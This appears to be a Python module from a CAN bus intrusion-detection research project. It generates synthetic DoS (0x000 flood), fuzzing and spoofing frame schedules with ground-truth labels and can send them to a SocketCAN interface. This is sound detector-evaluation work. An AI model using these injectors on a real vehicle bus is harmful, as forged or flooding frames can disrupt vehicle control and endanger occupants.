"""Fase 2 — Injetor de ataques sintéticos autorais.

Gera ataques em tempo real SOBRE o tráfego benigno de fundo (replay), em vez
de usar os ataques já rotulados dos datasets — evitando a ambiguidade de
sobreposição apontada na seção 4 (Fase 2) do CONTEXTO_PROJETO.md. Cada frame
injetado carrega ground-truth (meta) com o tipo de ataque e o instante de
início, usados para medir latência de detecção e FP entre IDs.

Ataques (parametrizáveis), com racional na literatura:
- DoS: flood do ID de maior prioridade 0x000 com payload máximo, alta taxa —
  ocupa a arbitragem do barramento (Lampe & Meng, 2024, seção 2.2.1;
  CAN-MIRGU IV-B usa 0x000 a cada 0,001-0,02 s).
- Fuzzing: ID e payload aleatórios (seed fixa) a taxa média — reconhecimento/
  disrupção (idem, 2.2.2).
- Spoofing (fabricação): injeta em um ID legítimo alvo, à taxa nativa, um
  payload forjado — dobra a frequência do ID e falsifica seu conteúdo
  (idem, 2.2.5; equivalente ao masquerade-por-fabricação do ROAD).

O agendamento é retornado como lista de (offset_s, arb_id, payload_hex, meta),
consumível tanto pelo barramento simulado (SimSource) quanto por envio real a
uma interface SocketCAN (send_schedule_to_bus).
"""

import random

MAX_PAYLOAD = "FFFFFFFFFFFFFFFF"


def build_attack_schedule(attack: str, start_s: float, duration_s: float,
                          *, rate_hz: float = None, target_id: int = 0xD0,
                          seed: int = 42) -> list:
    """Retorna lista de (offset_s, arb_id, payload_hex, meta) do ataque."""
    rng = random.Random(seed)
    events = []
    meta_common = {"attack": attack, "attack_start_s": start_s,
                   "injected": True}

    if attack == "dos":
        rate = rate_hz or 1000.0
        arb_id = 0x000
        t = start_s
        while t < start_s + duration_s:
            events.append((t, arb_id, MAX_PAYLOAD,
                           dict(meta_common, target_id=arb_id)))
            t += 1.0 / rate

    elif attack == "fuzzing":
        rate = rate_hz or 500.0
        t = start_s
        while t < start_s + duration_s:
            arb_id = rng.randint(0, 0x7FF)
            payload = "".join(f"{rng.randint(0, 255):02X}" for _ in range(8))
            events.append((t, arb_id, payload,
                           dict(meta_common, target_id=None)))
            t += 1.0 / rate

    elif attack == "spoofing":
        rate = rate_hz or 100.0   # taxa nativa típica de um ID de 100 Hz
        t = start_s
        while t < start_s + duration_s:
            # payload forjado: valor extremo em um byte (falsifica sinal)
            payload = "0000000000FF0000"
            events.append((t, target_id, payload,
                           dict(meta_common, target_id=target_id)))
            t += 1.0 / rate
    else:
        raise ValueError(f"ataque desconhecido: {attack}")

    return events


def send_schedule_to_bus(schedule: list, channel: str = "vcan0",
                         t0_monotonic: float = None) -> dict:
    """Envia o agendamento a uma interface SocketCAN real, respeitando os
    offsets. Retorna metadados (t_start real em relógio monotônico)."""
    import time
    import can

    bus = can.interface.Bus(channel=channel, interface="socketcan")
    sched = sorted(schedule, key=lambda e: e[0])
    base = sched[0][0]
    t0 = t0_monotonic or time.monotonic()
    start_mono = None
    try:
        for offset, arb_id, payload, meta in sched:
            target = t0 + (offset - base)
            now = time.monotonic()
            if target > now:
                time.sleep(target - now)
            if start_mono is None:
                start_mono = time.monotonic()
            bus.send(can.Message(arbitration_id=arb_id,
                                 data=bytes.fromhex(payload),
                                 is_extended_id=False))
    finally:
        bus.shutdown()
    return {"attack_start_mono": start_mono, "n_frames": len(sched)}
